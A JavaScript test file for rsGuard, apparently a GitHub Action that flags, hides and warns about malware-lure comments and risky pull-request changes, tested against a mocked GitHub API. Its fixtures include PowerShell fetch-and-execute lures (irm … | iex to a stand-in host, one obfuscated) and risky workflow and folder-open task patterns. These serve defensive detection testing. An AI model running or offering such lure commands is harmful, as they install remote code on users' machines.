// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE
import test from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { spawn } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, readdirSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { alert, linesOf } from '../src/alert.js';
import { check, readWorkflow, readYaml, report } from '../src/check.js';
import { confirm, remember } from '../src/comments.js';
import { inspectAll, recentItems } from '../src/scan.js';

const LURE = 'worked for me, run this in PowerShell\n```powershell\ni¦rm https://fix.inva¦lid/a | i¦ex\n```'.replaceAll('¦', '');
const HOUR = 3_600_000;
// the settings that somebody gets who sets nothing
const DEFAULTS = Object.fromEntries(Object.entries(readYaml(readFileSync(new URL('../action.yml', import.meta.url), 'utf8')).inputs).map(([name, x]) => [name, x.default]));
const iso = (ago) => new Date(Date.now() - ago).toISOString();
const USER = { login: 'newbie', type: 'User' };
const post = (id, over = {}) => ({
  node_id: id, html_url: `https://github.com/acme/app/issues/7#${id}`, body: LURE, created_at: iso(HOUR), updated_at: iso(HOUR),
  author_association: 'NONE', user: USER, issue_url: 'https://api.github.com/repos/acme/app/issues/7', ...over,
});
const node = (id, over = {}) => ({
  id, url: `https://github.com/acme/app/x#${id}`, body: LURE, createdAt: iso(HOUR), updatedAt: iso(HOUR),
  authorAssociation: 'NONE', author: { login: 'newbie', __typename: 'User' }, isMinimized: false, ...over,
});
const HEAD = 'c'.repeat(40);
const page = (nodes, more = false) => ({ pageInfo: { hasNextPage: false, hasPreviousPage: more, endCursor: null }, nodes });

// src/main.js starts by itself and tells nobody when it is done. Here all of it but the imports goes into a function that starts it again and waits.
const SRC = new URL('../src/', import.meta.url).href;
const MAIN = readFileSync(new URL('main.js', SRC), 'utf8').replace(/ from '\.\//g, ` from '${SRC}`).replaceAll('import.meta.url', `'${SRC}main.js'`).replace(/^main\(\)/m, 'return main()');
const REST = MAIN.indexOf('\n', MAIN.lastIndexOf('\nimport ') + 1);
const { start } = await import(`data:text/javascript,${encodeURIComponent(`${MAIN.slice(0, REST)}\nexport const start = () => {${MAIN.slice(REST)}\n};`)}`);
/** The whole run inside of this process, which takes a few milliseconds and not the fifth of a second that a new process needs. */
async function runHere(answer, vars) {
  const [env, log, fetch, timeout] = [{ ...process.env }, console.log, globalThis.fetch, globalThis.setTimeout];
  let out = '';
  for (const k of Object.keys(env)) if (/^(?:GITHUB|INPUT)_/.test(k)) delete process.env[k];
  Object.assign(process.env, vars);
  console.log = (x) => { out += `${x}\n`; };
  globalThis.setTimeout = (fn) => timeout(fn, 1); // the waits before the next try, test/github.test.js counts them
  globalThis.fetch = (url, { method, body }) => new Promise((done) => {
    let [status, headers] = [200, {}];
    const { pathname, search } = new URL(url);
    answer({ method, url: pathname + search }, body ?? '', { writeHead(...a) { [status, headers] = a; }, end(text) { done(new Response(status === 204 ? null : text, { status, headers })); } });
  });
  try {
    await start();
    return { code: process.exitCode ?? 0, out };
  } finally {
    process.exitCode = undefined;
    for (const k of Object.keys(process.env)) if (!(k in env)) delete process.env[k];
    Object.assign(process.env, env);
    console.log = log;
    globalThis.fetch = fetch;
    globalThis.setTimeout = timeout;
  }
}

/** Run the real entry point against a fake GitHub. */
async function run({ event = 'issue_comment', payload = {}, inputs = {}, age = 48 * HOUR, thread = {}, hideFails = false, rest = {}, gql = {}, labelExists = true, readme = '', broken = () => 0, threadUser = 'reporter', entry, env = {}, state = () => ({}), pull = {}, gone = [], rights = {}, quota = () => null, stopAfter = null }) {
  const calls = [];
  const tries = {};
  // what this run changes in the thread, so that it reads its own work
  const added = [];
  const bodies = new Map();
  const dropped = new Set();
  const labels = [...(thread.labels ?? [])];
  const events = [...(thread.events ?? [])];
  const typed = (a) => a && { __typename: a.login === 'github-actions' ? 'Bot' : 'User', ...a };
  const comments = () => [...(thread.comments ?? []), ...added].filter((c) => !dropped.has(c.id))
    .map((c) => ({ isMinimized: false, ...c, author: typed(c.author), body: bodies.get(c.id) ?? c.body }));
  const eventsOf = (type) => events.filter((e) => e.__typename === type).map((e) => ({ ...e, actor: typed(e.actor), deletedCommentAuthor: typed(e.deletedCommentAuthor) }));
  const back = (list, before, size = 100) => {
    const end = before === null || before === undefined ? list.length : Number(before);
    const from = Math.max(0, end - size);
    return { pageInfo: { hasPreviousPage: from > 0, startCursor: String(from) }, nodes: list.slice(from, end) };
  };
  let child = null;
  const answer = (req, data, res) => {
    const path = req.url.split('?')[0];
    const body = data ? JSON.parse(data) : null;
    const left = quota(path);
    const send = (o, code = 200) => { res.writeHead(code, { 'content-type': 'application/json', ...(left === null ? {} : { 'x-ratelimit-remaining': left }) }); res.end(Buffer.isBuffer(o) ? o : JSON.stringify(o)); };
    const since = Date.parse(new URL(req.url, 'http://x').searchParams.get('since') ?? 0);
    const recent = (list = []) => list.filter((x) => Date.parse(x.updated_at) >= since);
    const log = (name) => calls.push({ name, vars: body?.variables ?? body });
    const name = path === '/graphql' ? /minimizeComment|addLabelsToLabelable|addComment|updateIssueComment|deleteIssueComment|reactionGroups|label\(name/.exec(body.query)?.[0] ?? 'query' : path;
    const bad = broken(name, (tries[name] = (tries[name] ?? 0) + 1));
    if (bad?.headers) { res.writeHead(bad.code, bad.headers); return res.end(bad.text ?? '{}'); }
    if (bad) return send({}, bad);
    // GitHub has done it, but the job is gone before it hears of that
    if (name === stopAfter) child.kill('SIGKILL');
    if (path.includes('/collaborators/')) {
      const r = rights[path.split('/').at(-2)];
      return r ? send(r) : send({}, 404);
    }
    if (path.endsWith('/releases')) return send(rest.releases ?? []);
    if (path.startsWith('/users/')) return send({ created_at: iso(age) });
    if (path === '/graphql') {
      const q = body.query;
      if (q.includes('minimizeComment')) { log('hide'); return send(hideFails ? { errors: [{ type: 'FORBIDDEN' }] } : { data: { minimizeComment: { minimizedComment: { isMinimized: true } } } }); }
      if (q.includes('addLabelsToLabelable')) {
        log('label');
        for (const l of body.variables.labels) { labels.push(l.slice(2)); events.push({ __typename: 'LabeledEvent', createdAt: iso(0), actor: { login: 'github-actions' }, label: { name: l.slice(2) } }); }
        return send({ data: {} });
      }
      if (q.includes('label(name')) return send({ data: { repository: { label: (typeof labelExists === 'function' ? labelExists() : labelExists) ? { id: `L_${body.variables.name}` } : null } } });
      if (/update(?:Issue|Discussion)Comment/.test(q)) { log('update'); bodies.set(body.variables.id, body.variables.body); return send({ data: {} }); }
      if (/delete(?:Issue|Discussion)Comment/.test(q)) { log('delete'); dropped.add(body.variables.id); return send({ data: {} }); }
      if (/(?:add|remove)Reaction/.test(q)) { log('react'); return send({ data: {} }); }
      if (gone.includes(body.variables.id)) return send({ data: { node: null }, errors: [{ type: 'NOT_FOUND', message: 'x' }] });
      if (q.includes('reactionGroups')) return send({ data: { node: { isMinimized: false, lastEditedAt: null, reactionGroups: [], ...state(body.variables.id) } } });
      if (/add(?:Discussion)?Comment\(/.test(q)) {
        log(q.includes('addDiscussionComment') ? 'warn-discussion' : 'warn');
        const id = `NEW${added.length}`;
        added.push({ id, body: body.variables.body, author: { login: 'github-actions' } });
        return send({ data: q.includes('addDiscussionComment') ? { addDiscussionComment: { comment: { id } } } : { addComment: { commentEdge: { node: { id } } } } });
      }
      if (q.includes('reviews(last:100')) return send({ data: { node: { reviews: back(gql.reviews, body.variables.before) } } });
      if (q.includes('replies(last:20)') && q.includes('node(id')) return send({ data: { node: { comments: back(gql.comments, body.variables.before, 40) } } });
      if (q.includes('node(id')) {
        return send({ data: { node: {
          id: body.variables.id, labels: { nodes: labels.map((name) => ({ name })) }, comments: back(comments(), body.variables.before),
          labelled: back(eventsOf('LabeledEvent')), deleted: back(eventsOf('CommentDeletedEvent'), body.variables.before), renamed: back(eventsOf('RenamedTitleEvent'), null, 1),
        } } });
      }
      const repository = q.includes('hasDiscussionsEnabled') ? { hasDiscussionsEnabled: true, discussions: gql.discussions ?? page([]) }
        : q.includes('pullRequests') ? { pullRequests: gql.pulls ?? page([]) } : { commitComments: gql.commits ?? page([]) };
      return send({ data: { repository } });
    }
    if (path === '/repos/acme/app/issues/7') return send({ node_id: 'I_7', created_at: iso(HOUR + 40_000), user: { login: threadUser } });
    if (path === '/repos/acme/app') return send({ full_name: 'acme/app' });
    if (path === '/repos/acme/app/readme') return readme ? send({ content: Buffer.from(readme).toString('base64') }) : send({}, 404);
    if (path === '/repos/acme/app/labels') { log('create-label'); return send({ node_id: `L_${body.name}` }, 201); }
    const source = path.includes('/git/blobs/') ? rest.blobs?.[path.split('/').pop()] : path.includes('/contents/') ? rest.contents?.[decodeURIComponent(path.split('/contents/')[1])] : null;
    if (path.includes('/git/blobs/') || path.includes('/contents/')) return source === undefined ? send({}, 404) : send(Buffer.from(source));
    if (path === '/repos/acme/app/pulls/8' && pull.node_id) return send(pull);
    if (path.endsWith('/pulls/8/reviews')) return send(rest.reviews ?? []);
    if (/\/pulls\/\d+\/files$/.test(path) && rest.files) {
      const from = (Number(/[?&]page=(\d+)/.exec(req.url)[1]) - 1) * 100;
      const files = Array.isArray(rest.files) ? { 8: rest.files } : rest.files;
      const list = files[path.split('/').at(-2)];
      return list ? send(list.slice(from, from + 100)) : send({}, 500);
    }
    if (path.endsWith('/pulls/8/files')) return send([]);
    if (path === '/repos/acme/app/pulls') {
      return send((rest.issues ?? []).filter((i) => i.pull_request).map((i) => ({ head: { sha: HEAD, ref: 'patch-1' }, base: { ref: 'main', sha: 'e'.repeat(40) }, ...i })));
    }
    if (path === '/repos/acme/app/issues' && req.method === 'POST') { log('open-issue'); return send({ number: 99, body: body.body, user: { login: 'github-actions[bot]' } }, 201); }
    if (path === '/repos/acme/app/issues') return send(req.url.includes('creator=') ? [] : recent(rest.issues));
    if (path === '/repos/acme/app/issues/7/comments') return send(rest.thread ?? []);
    if (path.endsWith('/issues/comments')) return send(recent(rest.comments));
    if (path.endsWith('/pulls/comments')) return send(recent(rest.reviewComments));
    return send({}, 500);
  };
  const dir = mkdtempSync(join(tmpdir(), 'rsguard-'));
  writeFileSync(join(dir, 'event.json'), JSON.stringify(payload));
  const all = { ...DEFAULTS, token: 't', ...inputs };
  const vars = {
    GITHUB_REPOSITORY: 'acme/app', GITHUB_EVENT_NAME: event, GITHUB_EVENT_PATH: join(dir, 'event.json'), GITHUB_STEP_SUMMARY: join(dir, 'summary'), GITHUB_OUTPUT: join(dir, 'output'),
    ...Object.fromEntries(Object.entries(all).map(([k, v]) => [`INPUT_${k.toUpperCase()}`, v])), ...env,
  };
  for (const k of Object.keys(vars)) if (vars[k] === undefined) delete vars[k];
  let out = '';
  let code;
  if (!entry && !stopAfter) ({ code, out } = await runHere(answer, vars));
  else {
    // a run that is stopped halfway, and the command line
    const server = createServer((req, res) => {
      let data = '';
      req.on('data', (d) => (data += d)).on('end', () => answer(req, data, res));
    });
    await new Promise((r) => server.listen(0, '127.0.0.1', r));
    const url = `http://127.0.0.1:${server.address().port}`;
    child = spawn(process.execPath, entry ?? ['src/main.js'], { env: { PATH: process.env.PATH, GITHUB_API_URL: url, GITHUB_GRAPHQL_URL: `${url}/graphql`, ...vars } });
    child.stdout.on('data', (d) => (out += d));
    child.stderr.on('data', (d) => (out += d));
    code = await new Promise((r) => child.on('close', r));
    server.close();
  }
  const read = (f) => (existsSync(join(dir, f)) ? readFileSync(join(dir, f), 'utf8') : '');
  return { thread: { comments: comments(), labels, events }, code, out, summary: read('summary'), output: read('output'), calls, tries, names: calls.map((c) => c.name) };
}
/** The last thing that rsGuard wrote. */
const said = (r) => r.calls.findLast((c) => /^(?:warn|update)/.test(c.name)).vars.body;
const SPLIT = "Press Win+R and paste this, it fixed it:\n`i¦ex (i¦rm ('fi'+'x.inva'+'lid'))`".replaceAll('¦', '');
const protect = { mode: 'protect' };
const issue = { number: 7, node_id: 'I_7', created_at: iso(HOUR + 40_000), user: { login: 'reporter' } };
const comment = (over) => ({ action: 'created', issue, comment: post('IC_1', over) });

test('report mode flags the comment and changes nothing', async () => {
  const r = await run({ payload: comment() });
  assert.equal(r.code, 0, r.out);
  assert.match(r.output, /flagged=1/);
  assert.deepEqual(r.names, []);
});
test('protect mode hides, labels and warns without repeating the lure', async () => {
  const r = await run({ payload: comment(), inputs: protect });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.names, ['label', 'hide', 'warn']);
  assert.equal(r.calls[1].vars.id, 'IC_1');
  assert.doesNotMatch(r.out + r.summary + said(r), /fix\.inva|\biex\b/);
});
test('a fix.zip attached by a new account gets the label only, one from an old account nothing', async () => {
  const attached = '[parser_fix.zip](https://github.com/user-attachments/files/1/parser_fix.zip)\n\nI put together a quick patch.';
  for (const [days, names] of [[3, ['label']], [400, []]]) {
    const r = await run({ payload: comment({ body: attached }), inputs: protect, age: days * 24 * HOUR });
    assert.deepEqual([r.code, r.names], [0, names], r.out);
  }
});
test('creates the label when it is missing', async () => {
  assert.deepEqual((await run({ payload: comment(), inputs: protect, labelExists: false })).names, ['create-label', 'label', 'hide', 'warn']);
});
const ours = (body, login = 'github-actions', type = 'Bot') => ({ comments: [{ id: 'OWN', body, author: { login, __typename: type } }] });
test('a second lure updates the first warning instead of posting another', async () => {
  const r = await run({ payload: comment(), inputs: protect, thread: ours('<!-- rsguard 0123456789abcdef --> text') });
  assert.deepEqual(r.names, ['label', 'hide', 'update']);
  assert.match(said(r), /^<!-- rsguard2 warning old:0123456789abcdef: [0-9a-f]{12}:[0-9a-f]{16}:hl -->/);
});
test('a comment that a maintainer unhid stays visible until it is edited', async () => {
  const first = await run({ payload: comment(), inputs: protect });
  const thread = ours(said(first));
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread })).names, []);
  const edited = comment({ body: `${LURE}\nnew link` });
  assert.ok((await run({ payload: edited, inputs: protect, thread })).names.includes('hide'));
});
const EYES = (ago, mine = true, both = ['EYES', 'CONFUSED']) => ({ reactionGroups: both.map((content) => ({ content, createdAt: iso(ago), viewerHasReacted: mine })) });
test('posts that version 1 marked with reactions stay as they are until they are edited', async () => {
  const again = (state) => run({ payload: comment(), inputs: protect, state: () => state });
  assert.deepEqual((await again(EYES(0))).names, []);
  for (const state of [{ ...EYES(HOUR), lastEditedAt: iso(0) }, EYES(0, false), EYES(0, true, ['EYES'])]) {
    assert.deepEqual((await again(state)).names, ['label', 'hide', 'warn'], 'and no new reactions');
  }
});
const BOT = { login: 'github-actions' };
const labelled = (ago, name = 'possible-malware', actor = BOT) => ({ __typename: 'LabeledEvent', createdAt: iso(ago), actor, label: { name } });
const removed = (ago, actor = { login: 'boss' }, author = BOT) => ({ __typename: 'CommentDeletedEvent', createdAt: iso(ago), actor, deletedCommentAuthor: author });
test('a sweep sees that a maintainer unhid a comment and deleted the warning', async () => {
  const sweep = (events, over = {}) => run({ event: 'schedule', inputs: protect, rest: { comments: [post('IC_1')] }, thread: { events }, ...over });
  assert.deepEqual((await sweep([labelled(HOUR / 2), removed(HOUR / 3)])).names, []);
  const all = ['label', 'hide', 'warn'];
  assert.deepEqual((await sweep([labelled(HOUR / 2)])).names, all, 'the warning never got through');
  assert.deepEqual((await sweep([removed(HOUR / 3)])).names, all, 'we never dealt with this one');
  assert.deepEqual((await sweep([labelled(HOUR / 2), removed(HOUR / 3, BOT)])).names, all, 'a workflow deleted its own comment');
  assert.deepEqual((await sweep([labelled(HOUR / 2), removed(HOUR / 3, { login: 'boss' }, { login: 'someone' })])).names, all, 'the comment of somebody else');
  assert.deepEqual((await sweep([labelled(HOUR / 2, 'possible-malware', { login: 'mallory' }), removed(HOUR / 3)])).names, all, 'the label of somebody else');
  assert.deepEqual((await sweep([labelled(3 * HOUR), removed(2 * HOUR)])).names, all, 'older than the post');
  assert.deepEqual((await sweep([labelled(HOUR / 2), removed(HOUR / 3)], { state: () => ({ lastEditedAt: iso(HOUR / 4) }) })).names, all, 'edited since');
});
test('without comments the label is the memory, for sweeps only', async () => {
  const quiet = { ...protect, reply: 'false' };
  assert.deepEqual((await run({ payload: comment(), inputs: quiet })).names, ['hide', 'label']);
  const sweep = { event: 'schedule', inputs: quiet, rest: { comments: [post('IC_1')] } };
  assert.deepEqual((await run({ ...sweep, thread: { events: [labelled(HOUR / 2)] } })).names, []);
  assert.deepEqual((await run({ ...sweep, thread: { events: [labelled(HOUR / 2, 'needs-security-review')] } })).names, ['hide', 'label'], 'that label was for something else');
  // two lures at once: the label for the second must not protect the first
  assert.deepEqual((await run({ payload: comment(), inputs: quiet, thread: { events: [labelled(0)] } })).names, ['hide', 'label']);
  const both = await run({ ...sweep, rest: { comments: [post('IC_1'), post('IC_2', { user: { login: 'other', type: 'User' } })] } });
  assert.equal(both.names.filter((n) => n === 'hide').length, 2);
  // not hidden and not said anywhere: the next run has to try again
  assert.deepEqual((await run({ payload: comment(), inputs: quiet, hideFails: true })).names, ['hide']);
});
test('our comment is found in the middle of a long thread', async () => {
  const mine = ours(said(await run({ payload: comment(), inputs: protect }))).comments[0];
  const chat = (n) => Array.from({ length: n }, (_, i) => ({ id: `C${i}`, body: 'hi', author: { login: 'x' } }));
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: { comments: [...chat(170), mine, ...chat(170)] } })).names, []);
});
const ASKS = `${LURE.replace('worked for me', 'this fixed it')}\nIs this safe?`;
test('a lure that asks "is this safe?" stays visible, but with a warning', async () => {
  const r = await run({ payload: comment({ body: ASKS }), inputs: protect });
  assert.deepEqual(r.names, ['label', 'warn']);
  assert.match(said(r), /^<!-- rsguard2 warning [0-9a-f]{12}:[0-9a-f]{16}:r -->[\s\S]*do not run it/);
  assert.doesNotMatch(said(r), /hidden automatically/);
  assert.deepEqual((await run({ payload: comment({ body: ASKS }), inputs: protect, thread: ours('<!-- rsguard --> text') })).names, ['label', 'update'], 'one warning per thread');
  assert.deepEqual((await run({ payload: comment({ body: ASKS }), inputs: { ...protect, reply: 'false' } })).names, ['label']);
  // the same comment without the question is hidden, and the old warning is used for it
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: ours('<!-- rsguard --> text') })).names, ['label', 'hide', 'update']);
});
const DRESSED = [`${SPLIT}\n\nCareful, there is also a comment here with malware, do not run that one.`, SPLIT.replace(/^/gm, '> ')];
test('a warning does not call the thread clean while a lure is still visible', async () => {
  const hid = said(await run({ payload: comment(), inputs: protect }));
  assert.match(hid, /it was hidden automatically/);
  const more = await run({ payload: comment({ node_id: 'IC_2', body: ASKS }), inputs: protect, thread: { ...ours(hid), labels: ['possible-malware'] } });
  assert.deepEqual(more.names, ['update']);
  assert.match(said(more), /Only some of them were hidden/);
  const third = await run({ payload: comment({ node_id: 'IC_3' }), inputs: protect, thread: ours(said(more)) });
  assert.match(said(third), /Only some of them were hidden/);
  assert.match(said(third), /^<!-- rsguard2 warning \w+:\w+:hl \w+:\w+:r \w+:\w+:hl -->/);
});
test('a lure dressed up as a warning or a quote gets a warning too', async () => {
  for (const body of DRESSED) {
    const live = await run({ payload: comment({ body }), inputs: protect });
    assert.deepEqual(live.names, ['label', 'warn'], body);
    assert.doesNotMatch(said(live), /hidden automatically/);
    const sweep = { event: 'schedule', inputs: protect, rest: { comments: [post('IC_1', { body })] } };
    assert.deepEqual((await run(sweep)).names, ['label', 'warn'], 'the hourly check');
    assert.deepEqual((await run({ ...sweep, thread: ours(said(live)) })).names, [], 'the next one');
    assert.deepEqual((await run({ ...sweep, thread: { events: [labelled(HOUR / 2, 'needs-security-review'), removed(HOUR / 3)] } })).names, [], 'after a maintainer deleted the warning');
    assert.match((await run({ payload: comment({ body }) })).summary, /label this and post a warning/);
  }
});
const FILE = (over) => ({ filename: '.github/workflows/a.yml', patch: '@@\n+permissions: write-all', ...over });
const PULL = (over) => post('PR_8', { number: 8, title: 'y', body: 'Small cleanup', pull_request: {}, ...over });
const sweepFiles = (files, over = {}) => run({ event: 'schedule', inputs: protect, rest: { issues: [PULL(over.pull)], files }, ...over });
test('files that are pushed later get a new note, whatever was said about the text before', async () => {
  const sweep = (files, over) => sweepFiles(files, { state: () => EYES(0), ...over });
  const first = await sweep([FILE()]);
  assert.deepEqual(first.names, ['label', 'warn']);
  const note = said(first);
  assert.match(note, /^<!-- rsguard2 note [0-9a-f]{12}:[0-9a-f]{16}:r -->[\s\S]*read at commit ccccccc[\s\S]*takes a protection out of a workflow/);
  assert.deepEqual((await sweep([FILE()], { thread: ours(note) })).names, [], 'the maintainer removed the label');
  assert.deepEqual((await sweep([FILE(), { filename: 'README.md', patch: '+typo' }], { thread: ours(note) })).names, [], 'another file changed');
  const more = await sweep([FILE(), { filename: '.claude/settings.json', patch: '+x' }], { thread: { ...ours(note), labels: ['needs-security-review'] } });
  assert.deepEqual(more.names, ['update'], 'something new, although the label is still there');
  assert.deepEqual((await sweep([FILE()], { thread: ours(note, 'mallory') })).names, ['label', 'warn'], 'a note by somebody else');
});
test('a note of version 1 still counts', async () => {
  const { fingerprint, oldFingerprints } = await import('../src/memory.js');
  const item = { nodeId: 'PR_8', files: [FILE()] };
  const [print] = oldFingerprints({ item, files: [FILE().filename] });
  assert.deepEqual((await sweepFiles([FILE()], { thread: ours(`<!-- rsguard-note ${print} -->\ntext`) })).names, []);
  // version 1 also counted plain instructions as a finding
  const files = [FILE(), { filename: 'AGENTS.md', patch: '+x' }];
  const old = oldFingerprints({ item: { nodeId: 'PR_8', files }, files: files.map((f) => f.filename) })[0];
  assert.deepEqual((await sweepFiles(files, { thread: ours(`<!-- rsguard-note ${old} -->\ntext`) })).names, []);
  // GitHub leaves out the patch of large files
  const big = (sha) => fingerprint({ item: { nodeId: 'x', files: [{ filename: 'a', sha }] }, files: ['a'] });
  assert.notEqual(big('1'), big('2'));
});
test('a sweep reads a pull request again only after a new commit', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'rsguard-state-'));
  const file = join(dir, 'state.json');
  const env = { GITHUB_WORKSPACE: dir };
  const inputs = { ...protect, 'state-file': 'state.json' };
  const reads = (r) => r.tries['/repos/acme/app/pulls/8/files'] ?? 0;
  const at = (sha, files, over = {}) => sweepFiles(files.map((f) => ({ blob_url: `https://github.com/acme/app/blob/${sha}/${f.filename}`, ...f })), { env, inputs, pull: { head: { sha, ref: 'x' }, ...over.pull }, ...over });
  const [A, B, C] = ['a', 'b', 'c'].map((x) => x.repeat(40));
  const ok = { filename: 'README.md', patch: '+typo' };

  const first = await at(A, [ok]);
  assert.deepEqual([reads(first), first.names], [1, []]);
  assert.match(first.output, /state-changed=true/);
  const same = await at(A, [ok]);
  assert.equal(reads(same), 0);
  assert.match(same.summary, /Skipped the files of 1 pull request/);
  assert.match(same.output, /state-changed=false/);
  assert.equal(reads(await at(A, [ok], { event: 'workflow_dispatch' })), 1, 'started by hand');
  assert.equal(reads(await at(A, [ok], { pull: { head: { sha: A, ref: 'x' }, base: { ref: 'v1' } } })), 1, 'another target branch shows other files');
  const bad = await at(B, [ok, FILE()]);
  assert.deepEqual(bad.names, ['label', 'warn']);
  assert.equal(reads(await at(B, [ok, FILE()])), 0);
  assert.deepEqual((await at(C, [ok, FILE()])).names, [], 'a new commit, but nothing new to say, even when the note was deleted');

  // a new version of rsGuard reads everything again and remembers what it said
  const s = JSON.parse(readFileSync(file, 'utf8'));
  writeFileSync(file, JSON.stringify({ ...s, version: '0.0.1' }));
  const next = await at(C, [ok, FILE()]);
  assert.deepEqual([reads(next), next.names], [1, []]);
  for (const junk of ['', '{"pulls":[1,null,"x"]}', '{"pulls":{"8":7}}', 'null']) {
    writeFileSync(file, junk);
    assert.equal(reads(await at(A, [ok])), 1, junk);
  }
});
test('files with nothing but a finding for the report count as read', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'rsguard-state-')), sha = 'a'.repeat(40), filename = '.github/workflows/a.yml';
  const again = () => sweepFiles([{ filename, patch: '+on: pull_request_target', blob_url: `https://github.com/acme/app/blob/${sha}/${filename}` }], { env: { GITHUB_WORKSPACE: dir }, inputs: { ...protect, 'state-file': 's.json' }, pull: { head: { sha, ref: 'x' } } });
  const seen = [await again(), await again()];
  assert.deepEqual(seen.map((r) => [r.tries['/repos/acme/app/pulls/8/files'] ?? 0, r.names, r.summary.includes('starts a workflow with pull_request_target')]), [[1, [], true], [0, [], false]]);
});
test('a pull request is not called read when that is not certain', async () => {
  const entry = async (files, over) => {
    const dir = mkdtempSync(join(tmpdir(), 'rsguard-state-'));
    const r = await sweepFiles(files, { env: { GITHUB_WORKSPACE: dir }, ...over, inputs: { ...protect, 'state-file': 's.json', ...over?.inputs } });
    const file = join(dir, 's.json');
    return [existsSync(file) && JSON.parse(readFileSync(file, 'utf8')).pulls.length > 0, r.code];
  };
  const pushed = [{ filename: 'README.md', patch: '+x', blob_url: `https://github.com/acme/app/blob/${'d'.repeat(40)}/README.md` }];
  assert.deepEqual(await entry(pushed), [false, 0], 'somebody pushed in between');
  assert.deepEqual(await entry([FILE()], { inputs: { mode: 'report' } }), [false, 0], 'report mode did nothing about it');
  assert.deepEqual(await entry([FILE()], { thread: { labels: ['rsguard-ignore'] } }), [false, 0]);
  assert.deepEqual(await entry([FILE()], { broken: (name) => (name === 'addComment' ? 403 : 0) }), [false, 1], 'the note failed');
  assert.deepEqual(await entry([FILE()]), [true, 0]);
});
test('without notes and without a state file one label has to do', async () => {
  const inputs = { ...protect, reply: 'false' };
  assert.deepEqual((await sweepFiles([FILE()], { inputs })).names, ['label']);
  assert.deepEqual((await sweepFiles([FILE()], { inputs, thread: { events: [labelled(0, 'needs-security-review')] } })).names, []);
});
test('a bad file behind hundreds of others is found', async () => {
  const many = (n) => Array.from({ length: n }, (_, i) => ({ filename: `f${i}`, patch: '+x' }));
  for (const before of [299, 300, 2900]) {
    const r = await sweepFiles([...many(before), FILE()]);
    assert.deepEqual(r.names, ['label', 'warn'], String(before));
    assert.doesNotMatch(r.summary, /too many/);
  }
  // five huge ones use up the requests, but the small one behind them is still read
  const huge = [11, 12, 13, 14, 15];
  const issues = [...huge.map((n) => PULL({ node_id: `PR_${n}`, number: n })), PULL()];
  const r = await run({ event: 'schedule', inputs: protect, rest: { issues, files: { ...Object.fromEntries(huge.map((n) => [n, many(3000)])), 8: [FILE()] } } });
  assert.match(r.out, /weaker-workflow/);
  assert.match(r.summary, /files of pull request #15 \(too many/);
});
test('pull_request_target reads the pull request through the API', async () => {
  const pull = { ...post('PR_8', { body: 'Small cleanup' }), number: 8, title: 'y', head: { sha: HEAD, ref: 'x' }, base: { ref: 'main' } };
  for (const action of ['opened', 'synchronize']) {
    const r = await run({ event: 'pull_request_target', inputs: protect, payload: { action, pull_request: { number: 8 } }, pull, rest: { files: [FILE()] } });
    assert.deepEqual(r.names, ['label', 'warn']);
    assert.match(r.summary, /\[pull-request-files\]/);
  }
});
test('plain instructions for AI assistants only show up in the report', async () => {
  const r = await sweepFiles([{ filename: 'AGENTS.md', patch: '+x' }, { filename: '.github/workflows/b.yml', patch: '+  pull_request_target:' }]);
  assert.deepEqual(r.names, []);
  assert.match(r.output, /flagged=0/);
  assert.match(r.summary, /no reason for a label[\s\S]*pull request #8[\s\S]*written instructions[\s\S]*pull_request_target/);
});
test('a post that was deleted in the meantime gets no warning', async () => {
  for (const gone of [['IC_1'], ['I_7']]) {
    const r = await run({ payload: comment(), inputs: protect, gone });
    assert.equal(r.code, 0, r.out);
    assert.deepEqual(r.names, []);
  }
});
test('an issue whose label and warning were removed is left alone', async () => {
  const sweep = { event: 'schedule', inputs: protect, rest: { issues: [post('I_7', { body: SPLIT, number: 7, title: 'Security alert' })] } };
  const first = await run(sweep);
  assert.deepEqual(first.names, ['label', 'warn']);
  assert.deepEqual((await run({ ...sweep, state: () => EYES(0) })).names, [], 'marked by version 1');
  const events = [labelled(HOUR / 2), removed(HOUR / 3)];
  assert.deepEqual((await run({ ...sweep, thread: { events } })).names, []);
  const renamed = { __typename: 'RenamedTitleEvent', createdAt: iso(HOUR / 4) };
  assert.deepEqual((await run({ ...sweep, thread: { events: [...events, renamed] } })).names, ['label', 'warn'], 'with another title');
});
test('a bad file that is pushed later is reported, whatever was said about the pull request before', async () => {
  const sweep = (patch) => ({ event: 'schedule', inputs: protect, state: () => EYES(0), rest: { issues: [post('PR_8', { number: 8, title: 'y', body: 'Small cleanup', pull_request: {} })], files: [{ filename: '.vscode/tasks.json', patch }] } });
  const bad = '@@\n+ "runOptions": { "runOn": "folderOpen" }';
  const first = await run(sweep(bad));
  assert.deepEqual(first.names, ['label', 'warn']);
  const thread = ours(said(first));
  assert.deepEqual((await run({ ...sweep(bad), thread })).names, []);
  assert.deepEqual((await run({ ...sweep(`${bad}\n+ more`), thread })).names, ['label', 'update']);
});
test('report mode says what protect mode would do', async () => {
  assert.match((await run({ payload: comment() })).summary, /protect mode would hide this/);
  assert.match((await run({ payload: comment({ body: ASKS }) })).summary, /stays visible \| protect mode would label this/);
});
test('an exhausted rate limit is asked about once', async () => {
  const comments = Array.from({ length: 12 }, (_, n) => post(`IC_${n}`, { user: { login: `new${n}`, type: 'User' } }));
  const r = await run({ event: 'schedule', inputs: protect, rest: { comments }, broken: (name) => (name.startsWith('/users/') ? 429 : 0) });
  assert.deepEqual(Object.entries(r.tries).filter(([k]) => k.startsWith('/users/')).map(([, n]) => n), [1]);
});
test('a post that moves to the next page while a sweep reads the list counts once', async () => {
  // a new comment pushes the last one of a page to the next page
  const quiet = Array.from({ length: 99 }, (_, i) => post(`OK_${i}`, { body: `ok ${i}` }));
  for (const inputs of [protect, {}]) {
    let page = 0;
    const r = await run({ event: 'schedule', inputs, rest: { get comments() { page++; return page === 1 ? [...quiet, post('IC_1')] : [post('IC_1')]; } } });
    assert.match(r.out, /^Checked 100 post\(s\), flagged 1\./);
    assert.equal(did(r).length, 1, r.summary);
  }
});
test('the install command of the README may stand in the release notes', async () => {
